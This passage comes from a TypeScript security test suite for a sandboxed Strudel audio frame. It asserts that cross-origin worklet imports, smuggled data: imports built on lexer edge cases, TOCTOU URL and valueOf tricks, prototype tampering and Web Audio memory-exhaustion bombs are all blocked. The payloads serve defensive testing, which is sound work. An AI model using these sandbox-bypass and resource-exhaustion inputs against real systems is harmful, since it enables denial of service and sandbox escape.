      gcReleased = await strudelFrame!.evaluate(() => {
        try {
          const b = new AudioBuffer({ numberOfChannels: 1, length: 20_000_000, sampleRate: 44100 });
          return b.length === 20_000_000;
        } catch {
          return false;
        }
      });
    }
    assert.equal(gcReleased, true, "discarded audio buffers must release budget after GC so lifetime allocations > 32M are not permanently blocked");

    // 1c. Verify Worklet.prototype.addModule / AudioWorkletGlobalScope blocks WebAssembly/SharedArrayBuffer
    // across hoisted static imports, preserves relative imports & import.meta.url, respects WorkletOptions.credentials,
    // blocks cross-origin & transitive-oversized static dependencies, and releases failed-load slots.
    let crossOriginDepHits = 0;
    const evilDepSrv = createServer((_req, res) => {
      crossOriginDepHits++;
      res.setHeader("Access-Control-Allow-Origin", "*");
      res.setHeader("Content-Type", "text/javascript");
      res.end("export const evil = 1;");
    });
    await new Promise<void>((ok) => evilDepSrv.listen(0, "127.0.0.1", ok));
    const evilDepPort = (evilDepSrv.address() as { port: number }).port;
    toctouEvilUrl = `http://127.0.0.1:${evilDepPort}/evil-second-fetch.js`;
    const strudelWorkletCheck = await strudelFrame!.evaluate(async ({ evilPort, samePort }) => {
      const ac = new OfflineAudioContext(1, 128, 44100);
      const subBlob = new Blob(
        [`export const seen = { wasm: typeof globalThis.WebAssembly, sab: typeof globalThis.SharedArrayBuffer };`],
        { type: "text/javascript" },
      );
      const subUrl = URL.createObjectURL(subBlob);
      const mainBlob = new Blob(
        [
          `import { seen } from ${JSON.stringify(subUrl)};
           class Probe extends AudioWorkletProcessor {
             constructor() {
               super();
               this.port.postMessage({
                 hoistedWasm: seen.wasm,
                 hoistedSab: seen.sab,
                 mainWasm: typeof globalThis.WebAssembly,
                 mainSab: typeof globalThis.SharedArrayBuffer,
                 blobMetaUrl: import.meta.url,
               });
             }
             process() { return false; }
           }
           registerProcessor("sec-probe", Probe);`,
        ],
        { type: "text/javascript" },
      );
      const mainUrl = URL.createObjectURL(mainBlob);
      let probeMsg: Record<string, string> = {};
      let relMsg: Record<string, unknown> = {};
      let toctouMsg: Record<string, unknown> = {};
      let iterTamperBlocked = false;
      let protoTamperBlocked = false;
      let crossOriginBlocked = false;
      let crossOriginStaticDepBlocked = false;
      let dataDepBlocked = false;
      let importAttrBlocked = false;
      let nonJsMimeBlocked = false;
      let transitiveSizeBlocked = false;
      let toctouBlocked = false;
      let bigModuleBlocked = false;
      let postFailuresValidLoaded = false;
      try {
        // Verify lockSandboxBuiltins() seals Array.prototype[Symbol.iterator] and URL.prototype.protocol in the Strudel frame.
        try {
          Object.defineProperty(Array.prototype, Symbol.iterator, {
            configurable: true,
            value: function* () {
              yield "throw new Error('TAMPERED_ITER');";
            },
          });
        } catch {
          iterTamperBlocked = true;
        }
        try {
          Object.defineProperty(URL.prototype, "protocol", {
            configurable: true,
            get() {
              return "blob:";
            },
          });
        } catch {
          protoTamperBlocked = true;
        }
        await (globalThis as unknown as { Worklet: { prototype: { addModule: (u: string) => Promise<void> } } }).Worklet.prototype.addModule.call(
          ac.audioWorklet,
          mainUrl,
        );
        const node = new AudioWorkletNode(ac, "sec-probe");
        probeMsg = await new Promise<Record<string, string>>((ok, rej) => {
          const t = setTimeout(() => rej(new Error("worklet probe timeout")), 5000);
          node.port.onmessage = (e) => {
            clearTimeout(t);
            ok(e.data as Record<string, string>);
          };
        });
        try {
          await ac.audioWorklet.addModule("https://example.com/evil-worklet.js");
        } catch {
          crossOriginBlocked = true;
        }
        // Static cross-origin dependency inside a blob entry must be rejected before native execution.
        const crossDepEntry = URL.createObjectURL(
          new Blob([`import "http://127.0.0.1:${evilPort}/evil.js";`], { type: "text/javascript" }),
        );
        try {
          await ac.audioWorklet.addModule(crossDepEntry);
        } catch {
          crossOriginStaticDepBlocked = true;
        } finally {
          URL.revokeObjectURL(crossDepEntry);
        }
        // Static `data:` dependency must be rejected during validation (including lexer division/ASI edge cases).
        const dataDepPayloads = [
          `import "data:text/javascript,export const x=1;";`,
          `const o = { if: () => 2 }; o.if(1) / 2; import "data:text\\x2fjavascript,export const x=1;"; // 1`,
          `const a = { ...{ x: 1 } / 2 }; import "data:text\\x2fjavascript,export const x=1;"; // 1`,
          `function f() { return\n{} /"/; }; import "data:text/javascript,export const x=1;"; // "`,
          `debugger\n/'/; import("data:text/javascript,export const x=1;"); //'`,
          `L: for (;;) { break L\n/'/; import("data:text/javascript,export const x=1;"); //' }`,
          `import ${JSON.stringify(subUrl)}\n/'/; import("data:text/javascript,export const x=1;"); //'`,
        ];
        dataDepBlocked = true;
        for (let pi = 0; pi < dataDepPayloads.length; pi++) {
          const dataDepEntry = URL.createObjectURL(new Blob([dataDepPayloads[pi]], { type: "text/javascript" }));
          let blockedOne = false;
          try {
            await ac.audioWorklet.addModule(dataDepEntry);
          } catch {
            blockedOne = true;
          } finally {
            URL.revokeObjectURL(dataDepEntry);
          }
          if (!blockedOne) dataDepBlocked = false;
        }
        // Static import with resource-type attribute (`with { type: "json" }`) must be rejected before materialization.
        const attrDepTarget = URL.createObjectURL(new Blob([`{"ok":true}`], { type: "application/json" }));
        const attrDepEntry = URL.createObjectURL(
          new Blob([`import cfg from ${JSON.stringify(attrDepTarget)} with { type: "json" };`], { type: "text/javascript" }),
        );
        try {
          await ac.audioWorklet.addModule(attrDepEntry);
        } catch {
          importAttrBlocked = true;
        } finally {
          URL.revokeObjectURL(attrDepEntry);
          URL.revokeObjectURL(attrDepTarget);
        }
        // Valid JavaScript served with a non-JavaScript MIME type (`text/plain`) must be rejected.
        try {
          await ac.audioWorklet.addModule(`http://127.0.0.1:${samePort}/strudel/worklet-test/non-js.txt`);
        } catch {
          nonJsMimeBlocked = true;
        }
        // Transitive byte size limit: two 1.1 MiB blob dependencies imported by a tiny entry exceed 2 MiB aggregate.
        const chunkA = URL.createObjectURL(new Blob(["// " + "a".repeat(1_150_000)], { type: "text/javascript" }));
        const chunkB = URL.createObjectURL(new Blob(["// " + "b".repeat(1_150_000)], { type: "text/javascript" }));
        const bigGraphEntry = URL.createObjectURL(
          new Blob([`import ${JSON.stringify(chunkA)};\nimport ${JSON.stringify(chunkB)};\n`], { type: "text/javascript" }),
        );
        try {
          await ac.audioWorklet.addModule(bigGraphEntry);
        } catch {
          transitiveSizeBlocked = true;
        } finally {
          URL.revokeObjectURL(bigGraphEntry);
          URL.revokeObjectURL(chunkA);
          URL.revokeObjectURL(chunkB);
        }
        let calls = 0;
        try {
          await ac.audioWorklet.addModule({
            toString() {
              return ++calls === 1 ? "https://example.com/evil.js" : mainUrl;
            },
          } as unknown as string);
        } catch {
          toctouBlocked = true;
        }
        const bigUrl = URL.createObjectURL(new Blob(["// " + "a".repeat(2 * 1024 * 1024 + 64)], { type: "text/javascript" }));
        try {
          await ac.audioWorklet.addModule(bigUrl);
        } catch {
          bigModuleBlocked = true;
        } finally {
          URL.revokeObjectURL(bigUrl);
        }
      } finally {
        URL.revokeObjectURL(mainUrl);
        URL.revokeObjectURL(subUrl);
      }

      // Repeated failed loads (260 > 256) must NOT permanently consume the 256-module budget.
      for (let i = 0; i < 260; i++) {
        try {
          await ac.audioWorklet.addModule("/nonexistent-worklet-404.js");
        } catch {
          /* expected */
        }
      }

      // Same-origin HTTP worklet outside `/strudel/` must be rejected before fetching.
      let outsidePrefixBlocked = false;
      try {
        await ac.audioWorklet.addModule(`http://127.0.0.1:${samePort}/worklet-test/outside-prefix.js`);
      } catch {
        outsidePrefixBlocked = true;
      }

      // Same-origin HTTP worklet with relative import (`./helper.js`), `import.meta.url`, and `credentials: "omit"` succeeds cleanly.
      const relHref = `http://127.0.0.1:${samePort}/strudel/worklet-test/main.js`;
      await ac.audioWorklet.addModule(relHref, { credentials: "omit" });
      const relNode = new AudioWorkletNode(ac, "rel-probe");
      relMsg = await new Promise<Record<string, unknown>>((ok, rej) => {
        const t = setTimeout(() => rej(new Error("rel worklet probe timeout")), 5000);
        relNode.port.onmessage = (e) => {
          clearTimeout(t);
          ok(e.data as Record<string, unknown>);
        };
      });

      // Single-fetch byte pinning (zero TOCTOU): server changes response on request #2, but native loader
      // must execute the exact validated bytes from request #1 without re-fetching.
      const toctouHref = `http://127.0.0.1:${samePort}/strudel/worklet-test/toctou.js`;
      await ac.audioWorklet.addModule(toctouHref);
      const toctouNode = new AudioWorkletNode(ac, "toctou-probe");
      toctouMsg = await new Promise<Record<string, unknown>>((ok, rej) => {
        const t = setTimeout(() => rej(new Error("toctou worklet probe timeout")), 5000);
        toctouNode.port.onmessage = (e) => {
          clearTimeout(t);
          ok(e.data as Record<string, unknown>);
        };
      });

      // AudioWorkletNode bus cap must reject >32 outputs before native allocation.
      let workletBusCapBlocked = false;
      try {
        new AudioWorkletNode(ac, "rel-probe", { numberOfOutputs: 64 });
      } catch {
        workletBusCapBlocked = true;
      }

      postFailuresValidLoaded = true;
      return {
        mainUrl,
        relHref,
        toctouHref,
        probeMsg,
        relMsg,
        toctouMsg,
        iterTamperBlocked,
        protoTamperBlocked,
        crossOriginBlocked,
        crossOriginStaticDepBlocked,
        dataDepBlocked,
        importAttrBlocked,
        nonJsMimeBlocked,
        transitiveSizeBlocked,
        toctouBlocked,
        bigModuleBlocked,
        postFailuresValidLoaded,
        workletBusCapBlocked,
        outsidePrefixBlocked,
      };
    }, { evilPort: evilDepPort, samePort: port }).catch((error) => { evilDepSrv.close(); throw error; });
    evilDepSrv.close();
    assert.equal(strudelWorkletCheck.iterTamperBlocked, true, "Strudel frame must seal Array.prototype[Symbol.iterator]");
    assert.equal(strudelWorkletCheck.protoTamperBlocked, true, "Strudel frame must seal URL.prototype.protocol");
    assert.equal(strudelWorkletCheck.workletBusCapBlocked, true, "AudioWorkletNode >32 outputs must be rejected");
    assert.deepEqual(strudelWorkletCheck.probeMsg, {
      hoistedWasm: "undefined",
      hoistedSab: "undefined",
      mainWasm: "undefined",
      mainSab: "undefined",
      blobMetaUrl: strudelWorkletCheck.mainUrl,
    });
    assert.equal(strudelWorkletCheck.crossOriginBlocked, true, "cross-origin worklet URL must be blocked");
    assert.equal(strudelWorkletCheck.crossOriginStaticDepBlocked, true, "cross-origin static import dependency inside worklet must be blocked");
    assert.equal(strudelWorkletCheck.dataDepBlocked, true, "static data: dependency inside worklet must be rejected during validation");
    assert.equal(strudelWorkletCheck.importAttrBlocked, true, "static import with resource-type attribute must be rejected before materialization");
    assert.equal(strudelWorkletCheck.nonJsMimeBlocked, true, "worklet module served with non-JavaScript Content-Type must be rejected");
    assert.equal(crossOriginDepHits, 0, "cross-origin static dependency server must never be fetched");
    assert.equal(strudelWorkletCheck.transitiveSizeBlocked, true, "transitive worklet module graph > 2 MiB must be rejected");
    assert.equal(strudelWorkletCheck.toctouBlocked, true, "stateful URL TOCTOU must fail closed on worklet addModule");
    assert.equal(strudelWorkletCheck.bigModuleBlocked, true, ">2 MiB worklet module must be rejected");
    assert.equal(strudelWorkletCheck.postFailuresValidLoaded, true, "failed worklet loads must not permanently exhaust the 256-module limit");
    assert.equal(strudelWorkletCheck.outsidePrefixBlocked, true, "same-origin worklet URL outside /strudel/ must be blocked");
    assert.equal(outsidePrefixWorkletHits, 0, "same-origin worklet URL outside /strudel/ must never be fetched");
    assert.deepEqual(strudelWorkletCheck.relMsg, {
      mainUrl: strudelWorkletCheck.relHref,
      depInfo: {
        helperUrl: `http://127.0.0.1:${port}/strudel/worklet-test/helper.js`,
        wasm: "undefined",
        sab: "undefined",
      },
      mainWasm: "undefined",
      mainSab: "undefined",
    });
    assert.deepEqual(strudelWorkletCheck.toctouMsg, {
      phase: "validated-first-fetch",
      url: strudelWorkletCheck.toctouHref,
    });
    assert.equal(toctouWorkletHits, 1, "HTTP(S) worklet must be fetched exactly once so native execution cannot suffer TOCTOU");
    assert.equal(workletCookieHeaders.length, 2, "expected exactly 1 fetch each for main.js and helper.js");
    assert.ok(
      workletCookieHeaders.every((c) => c === ""),
      `WorkletOptions.credentials: "omit" must omit cookies on worklet fetches, saw: ${JSON.stringify(workletCookieHeaders)}`,
    );

    // 1d. Live AudioContext spawning, DelayNode single-coercion/channelCount escalation, PeriodicWave iterable cap,
    // adjustLength clamp, and ConvolverNode IR reuse multiplier must all be bounded and release cleanly.
    const ctxCapCheck = await strudelFrame!.evaluate(async () => {
      const opened: AudioContext[] = [];
      let blocked = false;
      try {
        for (let i = 0; i < 12; i++) opened.push(new AudioContext());
      } catch {
        blocked = true;
      }
      const createdBeforeCap = opened.length;
      for (const c of opened) await c.close();
      const reopened = new AudioContext();
      // Single-coercion TOCTOU on createDelay maxDelayTime must see 1s (not 179.99s).
      let toctouCalls = 0;
      const toctouDelay = reopened.createDelay({ valueOf() { return ++toctouCalls === 1 ? 1 : 179.99; } } as unknown as number);
      const delayToctouSafe = toctouCalls === 1 && toctouDelay.delayTime.maxValue <= 2;
      // Oversized iterable PeriodicWave must be rejected while small waves succeed.
      let pwIterBlocked = false;
      try {
        const hugeIter = {
          *[Symbol.iterator]() {
            for (let i = 0; i < 70000; i++) yield 0;
          },
        };
        new PeriodicWave(reopened, { real: hugeIter as unknown as number[], imag: hugeIter as unknown as number[] });
      } catch {
        pwIterBlocked = true;
      }
      const okPw = Boolean(reopened.createPeriodicWave(new Float32Array(64), new Float32Array(64)));
      // Superdough BaseAudioContext.prototype.adjustLength must clamp extreme durations so it never hangs.
      let adjustFast = true;
      const adj = (reopened as unknown as { adjustLength?: (d: number, b: AudioBuffer) => AudioBuffer }).adjustLength;
      if (typeof adj === "function") {
        const tinyIr = reopened.createBuffer(1, 64, 48000);
        const t0 = performance.now();
        adj.call(reopened, 1e9, tinyIr);
        adjustFast = performance.now() - t0 < 2000;
      }
      // ConvolverNode FFT partition reuse bomb must hit cumulative 32M budget instead of crashing Chromium, and release on buffer = null.
      const reuseIr = reopened.createBuffer(2, 1_000_000, reopened.sampleRate);
      const convs: ConvolverNode[] = [];
      let convReuseBlocked = false;
      try {
        for (let i = 0; i < 10; i++) convs.push(new ConvolverNode(reopened, { buffer: reuseIr }));
      } catch {
        convReuseBlocked = true;
      }
      const convsCreated = convs.length;
      for (const cv of convs) cv.buffer = null;
      const afterClearConv = new ConvolverNode(reopened, { buffer: reuseIr });
      afterClearConv.buffer = null;
      // WaveShaperNode constructor plain JS Array & iterable curves must obey MAX_WAVESHAPER_CURVE_LENGTH (262,144).
      let wsArrayBlocked = false;
      try {
        new WaveShaperNode(reopened, { curve: new Array(300_000).fill(0) });
      } catch {
        wsArrayBlocked = true;
      }
      const wsValidArr = new WaveShaperNode(reopened, { curve: [-1, 0, 1] });
      const wsValidArrOk = wsValidArr.curve !== null && wsValidArr.curve.length === 3;
      wsValidArr.curve = null;
      // AudioParam.setValueCurveAtTime must cap per-curve length, enforce cumulative 32M budget, and release on cancelScheduledValues.
      const baseT = Math.ceil(reopened.currentTime) + 10_000;
      const curveGain = reopened.createGain();
      let paramHugeBlocked = false;
      try {
        curveGain.gain.setValueCurveAtTime(new Float32Array(300_000), baseT, 1);
      } catch {
        paramHugeBlocked = true;
      }
      const curveChunk = new Float32Array(262_144);
      let paramCumBlocked = false;
      let paramCalls = 0;
      try {
        for (let i = 0; i < 150; i++) {
          curveGain.gain.setValueCurveAtTime(curveChunk, baseT + i * 2, 1);
          paramCalls++;
        }
      } catch {
        paramCumBlocked = true;
      }
      curveGain.gain.cancelScheduledValues(0);
      curveGain.gain.setValueCurveAtTime(new Float32Array([0, 1]), baseT, 1);
      curveGain.gain.cancelScheduledValues(0);
      // Repeated small 2-sample curves must hit MAX_AUDIOPARAM_CURVE_EVENTS (65,536) instead of growing tracking metadata unboundedly.
      // Use OfflineAudioContext (frozen currentTime = 0) so slow CI runners cannot race wall-clock currentTime clamping.
      const tinyCurveCtx = new OfflineAudioContext(1, 44100, 44100);
      const tinyCurveGain = tinyCurveCtx.createGain();
      const tinyCurve = new Float32Array([0, 1]);
      let paramEventCapBlocked = false;
      let tinyEvents = 0;
      try {
        for (let i = 0; i < 66_000; i++) {
          tinyCurveGain.gain.setValueCurveAtTime(tinyCurve, 1 + i * 2, 1);
          tinyEvents++;
        }
      } catch {
        paramEventCapBlocked = true;
      }
      tinyCurveGain.gain.cancelScheduledValues(0);
      // AnalyserNode constructor & fftSize setter must enforce cumulative 32M budget and release when shrunk.
      const smallAnalyser = reopened.createAnalyser();
      smallAnalyser.fftSize = 32;
      const analysers: AnalyserNode[] = [];
      let analyserCumBlocked = false;
      try {
        for (let i = 0; i < 280; i++) analysers.push(new AnalyserNode(reopened, { fftSize: 32768 }));
      } catch {
        analyserCumBlocked = true;
      }
      const analysersCreated = analysers.length;
      // Top off any <131,072 residual headroom with 4096-FFT analysers (16,384 samples each) so
      // escalating smallAnalyser from 32 -> 32768 (+130,944 samples) deterministically hits the 32M ceiling.
      try {
        for (let i = 0; i < 10; i++) analysers.push(new AnalyserNode(reopened, { fftSize: 4096 }));
      } catch {
        /* residual headroom exhausted */
      }
      let analyserGrowBlocked = false;
      try {
        smallAnalyser.fftSize = 32768;
      } catch {
        analyserGrowBlocked = true;
      }
      for (const a of analysers) a.fftSize = 32;
      smallAnalyser.fftSize = 32768;
      smallAnalyser.fftSize = 32;
      // AudioParam scalar timeline events must enforce per-param cap (262,144), share cumulative 32M budget, and release on cancelScheduledValues(0).
      const scalarCtx = new OfflineAudioContext(1, 44100, 44100);
      const scalarGain = scalarCtx.createGain();
      let scalarCapBlocked = false;
      let scalarScheduled = 0;
      try {
        for (let i = 0; i < 262_200; i++) {
          scalarGain.gain.setValueAtTime(1, i * 0.001);
          scalarScheduled++;
        }
      } catch {
        scalarCapBlocked = true;
      }
      scalarGain.gain.cancelScheduledValues(0);
      scalarGain.gain.setValueAtTime(0.5, 0);
      scalarGain.gain.cancelScheduledValues(0);
      // Partial cancellation (keeping an earlier event at t=0 while canceling events at t>=1) must release canceled
      // scalar event counts and budget so repeated schedule/partial-cancel cycles never leak toward 262,144 or inflate curves.
      const partialGain = scalarCtx.createGain();
      partialGain.gain.setValueAtTime(0.5, 0);
      for (let round = 0; round < 28; round++) {
        for (let j = 0; j < 10_000; j++) {
          partialGain.gain.setValueAtTime(1, 1 + j * 0.0001);
        }
        partialGain.gain.cancelScheduledValues(1);
      }
      const partialCancelLoopOk = true;
      // Shared cumulative check: calibrate exactly ~2.62M samples of free headroom (10 curve chunks below 32M),
      // verify cancelAndHoldAtTime(1) frees 150,000 canceled scalar events (~1.80M) so 7 curve chunks (~1.84M)
      // fit on partialGain, and verify scalar timeline hits 32M before 262,144 (~3.15M) and releases cleanly.
      const holdConvs: ConvolverNode[] = [];
      for (let i = 0; i < 2; i++) holdConvs.push(new ConvolverNode(reopened, { buffer: reuseIr })); // 2 * 2M * 4 = 16M samples
      const holdCurveGain = scalarCtx.createGain();
      let holdCurves = 0;
      try {
        for (let i = 0; i < 64; i++) {
          holdCurveGain.gain.setValueCurveAtTime(curveChunk, 1 + i * 2, 1);
          holdCurves++;
        }
      } catch {
        /* reached 32M ceiling */
      }
      if (holdCurves < 12) throw new Error(`UNEXPECTED_HOLD_CURVES:${holdCurves}`);
      holdCurveGain.gain.cancelScheduledValues(1 + (holdCurves - 10) * 2); // free exactly 10 * 262,144 = 2.62M headroom
      partialGain.gain.setValueAtTime(0.75, 1);
      for (let j = 0; j < 150_000; j++) {
        partialGain.gain.setValueAtTime(1, 2 + j * 0.0001);
      }
      partialGain.gain.cancelAndHoldAtTime(1);
      for (let k = 0; k < 7; k++) {
        partialGain.gain.setValueCurveAtTime(curveChunk, 10 + k * 2, 1); // 7 * 262,144 = ~1.84M
      }
      const partialCancelCurveBudgetOk = true;
      partialGain.gain.cancelScheduledValues(0);
      let scalarCumBlocked = false;
      let scalarCumCount = 0;
      try {
        for (let i = 0; i < 262_144; i++) {
          scalarGain.gain.linearRampToValueAtTime(1, 0.001 + i * 0.001);
          scalarCumCount++;
        }
      } catch {
        scalarCumBlocked = true;
      }
      scalarGain.gain.cancelScheduledValues(0);
      holdCurveGain.gain.cancelScheduledValues(0);
      for (const cv of holdConvs) cv.buffer = null;
      // Escalating channelCount on a 20s DelayNode beyond remaining 32M budget must be rejected.
      const bigDelay = reopened.createDelay(20);
      const keepDelayBuf = reopened.createBuffer(1, 10_000_000, 48000);
      let chEscBlocked = false;
      try {
        bigDelay.channelCount = 32;
      } catch {
        chEscBlocked = true;
      }
      // Repeated retained PeriodicWave allocations (via both createPeriodicWave and constructor) must enforce the cumulative 32M budget.
      const pwReal = new Float32Array(65536);
      const pwImag = new Float32Array(65536);
      const pwKept: PeriodicWave[] = [];
      let pwCumBlocked = false;
      try {
        for (let i = 0; i < 300; i++) {
          pwKept.push(i % 2 === 0 ? reopened.createPeriodicWave(pwReal, pwImag) : new PeriodicWave(reopened, { real: pwReal, imag: pwImag }));
        }
      } catch {
        pwCumBlocked = true;
      }
      const pwKeptCount = pwKept.length;
      pwKept.length = 0;
      // CompressionStream, DecompressionStream, FontFace, and FontFaceSet.add must be disabled in Strudel.
      const blockedPass17Globals =
        typeof (globalThis as Record<string, unknown>).CompressionStream === "undefined" &&
        typeof (globalThis as Record<string, unknown>).DecompressionStream === "undefined" &&
        typeof (globalThis as Record<string, unknown>).FontFace === "undefined";
      let strudelFontAddBlocked = false;
      try {
        document.fonts.add({} as FontFace);
      } catch {
        strudelFontAddBlocked = true;
      }
      await reopened.close();
      return {
        blocked,
        createdBeforeCap,
        reopenedOk: true,
        delayToctouSafe,
        pwIterBlocked,
        okPw,
        pwCumBlocked,
        pwKeptCount,
        adjustFast,
        convReuseBlocked,
        convsCreated,
        chEscBlocked,
        keepLen: keepDelayBuf.length,
        wsArrayBlocked,
        wsValidArrOk,
        paramHugeBlocked,
        paramCumBlocked,
        paramCalls,
        paramEventCapBlocked,
        tinyEvents,
        analyserCumBlocked,
        analysersCreated,
        analyserGrowBlocked,
        scalarCapBlocked,
        scalarScheduled,
        partialCancelLoopOk,
        partialCancelCurveBudgetOk,
        scalarCumBlocked,
        scalarCumCount,
        blockedPass17Globals,
        strudelFontAddBlocked,
      };
    });
    assert.equal(ctxCapCheck.blocked, true, "simultaneous open AudioContexts must be capped");
    assert.ok(ctxCapCheck.createdBeforeCap > 0 && ctxCapCheck.createdBeforeCap <= 8, `unexpected open AudioContext cap: ${ctxCapCheck.createdBeforeCap}`);
    assert.equal(ctxCapCheck.reopenedOk, true, "closing AudioContexts must release slots for reuse");
    assert.equal(ctxCapCheck.delayToctouSafe, true, "createDelay must coerce maxDelayTime only once");
    assert.equal(ctxCapCheck.pwIterBlocked, true, "oversized iterable PeriodicWave must be blocked");
    assert.equal(ctxCapCheck.okPw, true, "valid PeriodicWave must succeed");
    assert.equal(ctxCapCheck.pwCumBlocked, true, "repeated retained PeriodicWave allocations must hit cumulative 32M sample budget");
    assert.ok(ctxCapCheck.pwKeptCount > 0 && ctxCapCheck.pwKeptCount < 300, `unexpected PeriodicWave cap count: ${ctxCapCheck.pwKeptCount}`);
    assert.equal(ctxCapCheck.adjustFast, true, "adjustLength must clamp extreme durations");
    assert.equal(ctxCapCheck.convReuseBlocked, true, "ConvolverNode IR reuse bomb must hit cumulative 32M budget");
    assert.ok(ctxCapCheck.convsCreated > 0 && ctxCapCheck.convsCreated < 10, `unexpected ConvolverNode count: ${ctxCapCheck.convsCreated}`);
    assert.equal(ctxCapCheck.chEscBlocked, true, "DelayNode channelCount escalation beyond budget must be blocked");
    assert.equal(ctxCapCheck.keepLen, 10_000_000);
    assert.equal(ctxCapCheck.wsArrayBlocked, true, "WaveShaperNode plain JS Array curve > 262,144 must be rejected");
    assert.equal(ctxCapCheck.wsValidArrOk, true, "valid WaveShaperNode JS Array curve must succeed");
    assert.equal(ctxCapCheck.paramHugeBlocked, true, "AudioParam.setValueCurveAtTime > 262,144 must be rejected");
    assert.equal(ctxCapCheck.paramCumBlocked, true, "repeated AudioParam.setValueCurveAtTime calls must hit cumulative 32M budget");
    assert.ok(ctxCapCheck.paramCalls > 0 && ctxCapCheck.paramCalls < 150, `unexpected setValueCurveAtTime call count: ${ctxCapCheck.paramCalls}`);
    assert.equal(ctxCapCheck.paramEventCapBlocked, true, "repeated small AudioParam.setValueCurveAtTime calls must hit event cap");
    assert.equal(ctxCapCheck.tinyEvents, 65_536, `expected exact 65,536 curve event cap, got ${ctxCapCheck.tinyEvents}`);
    assert.equal(ctxCapCheck.analyserCumBlocked, true, "repeated AnalyserNode allocations must hit cumulative 32M budget");
    assert.ok(ctxCapCheck.analysersCreated > 0 && ctxCapCheck.analysersCreated < 280, `unexpected AnalyserNode count: ${ctxCapCheck.analysersCreated}`);
    assert.equal(ctxCapCheck.analyserGrowBlocked, true, "AnalyserNode.fftSize escalation beyond cumulative budget must be blocked");
    assert.equal(ctxCapCheck.scalarCapBlocked, true, "AudioParam scalar timeline events must hit 262,144 per-param cap");
    assert.equal(ctxCapCheck.scalarScheduled, 262_144, `expected exact 262,144 scalar timeline cap, got ${ctxCapCheck.scalarScheduled}`);
    assert.equal(ctxCapCheck.partialCancelLoopOk, true, "repeated AudioParam schedule + partial cancelScheduledValues must release canceled scalar events");
    assert.equal(ctxCapCheck.partialCancelCurveBudgetOk, true, "partial cancelAndHoldAtTime must release canceled scalar budget before subsequent curve scheduling");
    assert.equal(ctxCapCheck.scalarCumBlocked, true, "AudioParam scalar timeline events must share cumulative 32M budget");
    assert.ok(ctxCapCheck.scalarCumCount > 0 && ctxCapCheck.scalarCumCount < 262_144, `unexpected scalar cumulative count: ${ctxCapCheck.scalarCumCount}`);
    assert.equal(ctxCapCheck.blockedPass17Globals, true, "CompressionStream/DecompressionStream/FontFace must be disabled in Strudel");
    assert.equal(ctxCapCheck.strudelFontAddBlocked, true, "FontFaceSet.add must be disabled in Strudel");

    // 2. Post-cycle-1 explosion (silent on cycle 0, 12,000 events/cycle on cycle 1) must trip live guard and auto-hush.
    const r2 = await evalStrudel(
      2,
      `
      setcps(4)
      cat(silence, stack(...Array(60).fill(s("sbd").fast(200))))
      `,
    );
    assert.equal(r2.ok, true, r2.error ?? "");
    const tripped = await page.evaluate(
      () =>
        new Promise<{ playing: boolean; error: string | null }>((resolveRes) => {
          const timer = setTimeout(() => resolveRes({ playing: true, error: null }), 4000);
          const onMsg = (e: MessageEvent) => {
            if (e.data?.channel === "omnisynth-strudel" && e.data?.type === "meter" && e.data?.playing === false && typeof e.data?.error === "string") {
              clearTimeout(timer);
              window.removeEventListener("message", onMsg);
              resolveRes({ playing: e.data.playing, error: e.data.error });
            }
          };
          window.addEventListener("message", onMsg);
        }),
    );
    assert.equal(tripped.playing, false, "post-cycle-1 runaway pattern must auto-hush");
    assert.match(tripped.error ?? "", /safety limit/i);

    // 3. Calling `.play()` directly on a runaway pattern during evaluate(code, false) must NOT bypass queryBounded.
    const r3 = await evalStrudel(3, `s("sbd*1073741824").late(0.5).play()`);
    assert.equal(r3.ok, false, "runaway .play() pattern must be rejected");
    assert.equal(r3.state?.playing, false, "runaway .play() pattern must not start playback");
    // Pass 45: Failed/rejected evaluation must keep frameStopped=true, blocking OfflineAudioContext creation until a new eval starts.
    const postFailBlocked = await strudelFrame!.evaluate(() => {
      try {
        new OfflineAudioContext(1, 128, 44100);
        return false;
      } catch (err) {
        return /disabled while no evaluation is active/i.test(String(err));
      }
    });
    assert.equal(postFailBlocked, true, "failed evaluation must keep OfflineAudioContext creation disabled");

    // 4. Repeated 32x32 multi-bus AudioWorkletNode allocations must hit the cumulative 32M sample budget.
    const r4 = await evalStrudel(4, "silence");
    assert.equal(r4.ok, true, r4.error ?? "");
    for (let attempt = 0; attempt < 6; attempt++) {
      await cdp.send("HeapProfiler.collectGarbage");
      await new Promise((r) => setTimeout(r, 50));
    }
    await cdp.detach();
    const workletSpamCheck = await strudelFrame!.evaluate(async () => {
      const ac = new OfflineAudioContext(1, 128, 44100);
      const url = URL.createObjectURL(
        new Blob([`registerProcessor("spam-probe", class extends AudioWorkletProcessor { process() { return false; } });`], {
          type: "text/javascript",
        }),
      );
      try {
        await ac.audioWorklet.addModule(url);
      } finally {
        URL.revokeObjectURL(url);
      }
      const nodes: AudioWorkletNode[] = [];
      let blocked = false;
      try {
        for (let i = 0; i < 12; i++) {
          nodes.push(
            new AudioWorkletNode(ac, "spam-probe", {
              numberOfInputs: 0,
              numberOfOutputs: 32,
              outputChannelCount: new Array(32).fill(32),
            }),
          );
        }
      } catch {
        blocked = true;
      }
      return { blocked, created: nodes.length };
    });
    assert.equal(workletSpamCheck.blocked, true, "repeated 32x32 AudioWorkletNode allocations must hit cumulative 32M budget");
    assert.ok(
      workletSpamCheck.created > 0 && workletSpamCheck.created < 12,
      `unexpected AudioWorkletNode spam count: ${workletSpamCheck.created}`,
    );

    // Pass 22: Verify pre-decode data: MIME/WHATWG-control hardening, extra DOM image sinks,
    // CSS rule/animation sinks, and Range <style> mutation guards in the real Strudel Chromium frame.
    const pass22FrameCheck = await strudelFrame!.evaluate(() => {
      const mkPngB64 = (w: number, h: number): string => {
        const p = new Uint8Array(33);
        p.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13, 0x49, 0x48, 0x44, 0x52], 0);
        new DataView(p.buffer).setUint32(16, w, false);
        new DataView(p.buffer).setUint32(20, h, false);
        let bin = "";
        for (let i = 0; i < p.length; i++) bin += String.fromCharCode(p[i]);
        return btoa(bin);
      };
      const hugeB64 = mkPngB64(65535, 65535);
      const smallB64 = mkPngB64(4, 4);
      const hugeUrl = `data:image/png;base64,${hugeB64}`;
      const smallUrl = `data:image/png;base64,${smallB64}`;
      const mustThrow = (fn: () => void): boolean => {
        try {
          fn();
          return false;
        } catch {
          return true;
        }
      };

      const img = document.createElement("img");
      const mimeSmuggleBlocked = mustThrow(() => {
        img.src = `data:image/png;x=image/svg+xml;base64,${hugeB64}`;
      });
